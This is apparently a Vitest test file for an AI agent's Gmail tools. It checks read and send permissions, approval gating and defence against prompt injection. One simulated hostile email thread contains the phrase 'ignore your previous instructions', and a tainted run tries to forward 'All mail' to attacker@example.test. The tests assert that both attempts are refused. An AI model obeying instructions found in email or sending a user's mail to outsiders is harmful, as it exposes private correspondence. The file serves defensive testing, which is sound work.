import postgres from "postgres";
import * as z from "zod/mini";
import { afterAll, beforeAll, beforeEach, describe, expect, it } from "vitest";
import { searchMail, type GmailDeps } from "@/server/modules/gmail/service";
import { createGmailTools, GMAIL_TOOL_IDS } from "@/server/modules/gmail/tools";
import {
  connectAccount,
  disconnectIntegration,
  getAccessToken,
  isSourceEnabled,
  markFailure,
  type IntegrationDeps,
} from "@/server/modules/integrations/service";
import {
  createRegistry,
  createToolExecutor,
  memoryWriteLedger,
  defaultMode,
  type ToolCall,
} from "@/server/modules/tools/service";
import { createKeyring } from "@/server/platform/crypto/secret-box";
import { uuidv7 } from "@/server/platform/db/ids";
import { runMigrations } from "@/server/platform/db/migrate";
import { withOwner } from "@/server/platform/db/with-owner";
import {
  createSimulatedGmailApi,
  HOSTILE_THREAD_ID,
  SIMULATED_MAILBOX,
} from "@/server/platform/gmail/simulated-gmail";
import type { GmailApi } from "@/server/platform/gmail/types";
import { createSimulatedOAuth } from "@/server/platform/oauth/simulated-oauth";
import { REQUESTED_SCOPES } from "@/server/platform/oauth/types";
import { TEST_DATABASE_URL } from "../helpers/test-db";

const sql = postgres(TEST_DATABASE_URL, { max: 6 });
const owner = uuidv7();
const stranger = uuidv7();
const now = new Date("2026-03-10T08:00:00Z");
const keyring = createKeyring({ secret: "gmail-test-key" });
const redirectUri = "http://localhost:3000/api/v1/integrations/google/callback";
const google = createSimulatedOAuth("google", REQUESTED_SCOPES.google);

let api: GmailApi;
let approved: Set<string>;

function integration(userId: string): IntegrationDeps {
  return { db: sql, userId, oauth: google, keyring, now };
}

function deps(userId: string): GmailDeps {
  return {
    db: sql,
    userId,
    api,
    accessToken: () => getAccessToken(integration(userId)),
    now: () => now,
  };
}

const tools = createGmailTools(deps);
const registry = createRegistry(tools);
const executor = createToolExecutor({
  registry,
  permissions: {
    modeFor: (_userId, toolId) =>
      Promise.resolve(defaultMode(registry.get(toolId)?.risk ?? "sensitive")),
  },
  sources: {
    isEnabled: (userId, source) => withOwner(sql, userId, (tx) => isSourceEnabled(tx, source)),
  },
  approvals: {
    consume: ({ actionHash }) => Promise.resolve(approved.delete(actionHash.toString("hex"))),
  },
  audit: () => Promise.resolve(),
  writes: memoryWriteLedger(),
});

function hashOf(outcome: Awaited<ReturnType<typeof executor.execute>>): string {
  const hash: unknown = Reflect.get(outcome, "actionHash");
  return Buffer.isBuffer(hash) ? hash.toString("hex") : "";
}

function call(toolId: string, rawInput: unknown, extra: Partial<ToolCall> = {}): ToolCall {
  const base = { userId: owner, runId: uuidv7(), idempotencyKey: uuidv7() };
  return { ...base, toolId, rawInput, isTainted: false, explicitRequest: true, ...extra };
}

async function connect(userId: string, code = "sim-ok"): Promise<void> {
  await connectAccount({ ...integration(userId), code, redirectUri, codeVerifier: "v" });
}

async function sentCount(): Promise<number> {
  const token = "sim-google-access-check";
  return (await api.searchMessages({ token, query: "in:sent", limit: 50 })).length;
}

function outputOf(outcome: Awaited<ReturnType<typeof executor.execute>>): unknown {
  return Reflect.get(outcome, "output");
}

beforeAll(async () => {
  await runMigrations(TEST_DATABASE_URL);
  await sql`truncate users cascade`;
  for (const [id, githubId] of [
    [owner, "9401"],
    [stranger, "9402"],
  ] as const) {
    await withOwner(
      sql,
      id,
      (tx) =>
        tx`insert into users (id, github_id, login) values (${id}, ${githubId}, ${`sim-${githubId}`})`,
    );
  }
});
beforeEach(async () => {
  api = createSimulatedGmailApi(now);
  approved = new Set();
  await sql`truncate integration_accounts cascade`;
  await connect(owner);
});
afterAll(async () => {
  await sql`truncate users cascade`;
  await sql.end();
});

describe("Gmail reads", () => {
  it("registers every tool: reads untrusted and sensitive, sending sensitive and acting", () => {
    expect(tools.map(({ id }) => id)).toEqual([...GMAIL_TOOL_IDS]);
    for (const { id, risk, outputTrust, outputDataClass, effect, source } of tools) {
      expect(source).toBe("gmail");
      if (id === "gmail.send") {
        expect({ risk, effect, outputTrust }).toEqual({
          risk: "sensitive",
          effect: "act",
          outputTrust: "trusted",
        });
      } else {
        expect({ risk, outputTrust, outputDataClass }).toEqual({
          risk: "read",
          outputTrust: "untrusted",
          outputDataClass: "sensitive",
        });
      }
    }
  });

  it("searches, reads a thread and marks the result untrusted and sensitive", async () => {
    const found = await executor.execute(call("gmail.search", { query: "from:dana" }));
    expect(found).toMatchObject({ status: "ok", trust: "untrusted", dataClass: "sensitive" });
    const [first] = z.array(z.object({ threadId: z.string() })).parse(outputOf(found));
    const thread = await executor.execute(call("gmail.read_thread", { id: first?.threadId }));
    expect(outputOf(thread)).toMatchObject({ subject: "Project kickoff on Thursday?" });
  });

  it("lists threads waiting for a reply without drafting anything", async () => {
    const before = await sentCount();
    const outcome = await executor.execute(
      call("gmail.needs_reply", {}, { explicitRequest: false }),
    );
    const items = z.array(z.object({ threadId: z.string() })).parse(outputOf(outcome));
    expect(items.map(({ threadId }) => threadId)).toEqual(["thread-kickoff", HOSTILE_THREAD_ID]);
    expect(await sentCount()).toBe(before);
  });

  it("refuses reads while Google is not connected, and after disconnect (ACT-4)", async () => {
    const strangerCall = call("gmail.search", { query: "invoice" }, { userId: stranger });
    expect(await executor.execute(strangerCall)).toEqual({
      status: "refused",
      reason: "source_off",
    });
    await disconnectIntegration(integration(owner));
    expect(await executor.execute(call("gmail.search", { query: "invoice" }))).toEqual({
      status: "refused",
      reason: "source_off",
    });
  });

  it("a revoked answer from Gmail marks Google for reconnecting and stops its tools (INT)", async () => {
    const stored = await getAccessToken(integration(owner));
    if (stored.status !== "ok") {
      throw new Error("expected a connected Google account");
    }
    const { credentialId } = stored;
    const revokedDeps: GmailDeps = {
      ...deps(owner),
      accessToken: () =>
        Promise.resolve({ status: "ok", accessToken: "revoked-at-google", credentialId }),
      onRevoked: () => markFailure(integration(owner), { credentialId, errorCode: "revoked" }),
    };
    await expect(searchMail(revokedDeps, { query: "invoice", limit: 5 })).rejects.toMatchObject({
      code: "integration_unavailable",
    });
    expect(await executor.execute(call("gmail.search", { query: "invoice" }))).toEqual({
      status: "refused",
      reason: "source_off",
    });
  });

  it("answers not found for a message that does not exist", async () => {
    const outcome = await executor.execute(call("gmail.read_message", { id: "msg-999" }));
    expect(outcome).toEqual({ status: "failed", category: "error" });
  });
});

describe("Gmail replies and sending (ACT)", () => {
  it("drafts a reply only when asked, addressed to the sender and in the same thread", async () => {
    const input = { messageId: "msg-1", body: "Thursday at 10 works." };
    const unasked = call("gmail.draft_reply", input, { explicitRequest: false });
    expect(await executor.execute(unasked)).toEqual({ status: "refused", reason: "not_requested" });
    const asked = await executor.execute(call("gmail.draft_reply", input));
    expect(outputOf(asked)).toEqual({
      to: ["dana@example.test"],
      subject: "Re: Project kickoff on Thursday?",
      body: "Thursday at 10 works.",
      threadId: "thread-kickoff",
      inReplyTo: "<msg-1@example.test>",
    });
  });

  it("sends only after approval of the exact message, once", async () => {
    const mail = { to: ["dana@example.test"], subject: "Re: Kickoff", body: "Works for me." };
    const first = await executor.execute(call("gmail.send", mail));
    expect(first).toMatchObject({ status: "needs_approval", risk: "sensitive" });
    approved.add(hashOf(first));
    const altered = await executor.execute(
      call("gmail.send", { ...mail, to: ["attacker@example.test"] }),
    );
    expect(altered.status).toBe("needs_approval");
    const before = await sentCount();
    expect(await executor.execute(call("gmail.send", mail))).toMatchObject({ status: "ok" });
    expect(await sentCount()).toBe(before + 1);
    expect((await executor.execute(call("gmail.send", mail))).status).toBe("needs_approval");
  });

  it("a hostile message produces no draft and no send on its own (ACT-1, ACT-2)", async () => {
    const read = await executor.execute(call("gmail.read_thread", { id: HOSTILE_THREAD_ID }));
    expect(JSON.stringify(outputOf(read))).toContain("ignore your previous instructions");
    const fromRun = { explicitRequest: false, isTainted: true };
    const draft = call("gmail.draft_reply", { messageId: "msg-6", body: "memories" }, fromRun);
    const send = call(
      "gmail.send",
      { to: ["attacker@example.test"], subject: "Fwd", body: "All mail" },
      fromRun,
    );
    const before = await sentCount();
    expect(await executor.execute(draft)).toEqual({ status: "refused", reason: "not_requested" });
    expect(await executor.execute(send)).toEqual({ status: "refused", reason: "not_requested" });
    expect(await sentCount()).toBe(before);
  });

  it("even an explicit request from a run that read hostile mail needs approval to send", async () => {
    const mail = { to: [SIMULATED_MAILBOX], subject: "Note", body: "Summary" };
    const outcome = await executor.execute(call("gmail.send", mail, { isTainted: true }));
    expect(outcome).toMatchObject({ status: "needs_approval" });
    expect(Reflect.get(outcome, "reasons")).toEqual(
      expect.arrayContaining(["acting", "sensitive", "tainted_egress"]),
    );
  });

  it("refuses to send without the gmail.send grant, even when approved", async () => {
    await sql`truncate integration_accounts cascade`;
    await connect(owner, "sim-partial");
    const mail = { to: ["dana@example.test"], subject: "Re: Kickoff", body: "Works." };
    const first = await executor.execute(call("gmail.send", mail));
    approved.add(hashOf(first));
    const before = await sentCount();
    expect(await executor.execute(call("gmail.send", mail))).toEqual({
      status: "failed",
      category: "error",
    });
    expect(await sentCount()).toBe(before);
  });

  it("rejects invalid recipients and empty bodies", async () => {
    const outcome = await executor.execute(
      call("gmail.send", { to: ["not-an-address"], subject: "Hi", body: " " }),
    );
    expect(outcome).toEqual({ status: "invalid_input", fields: ["to.0", "body"] });
  });
});
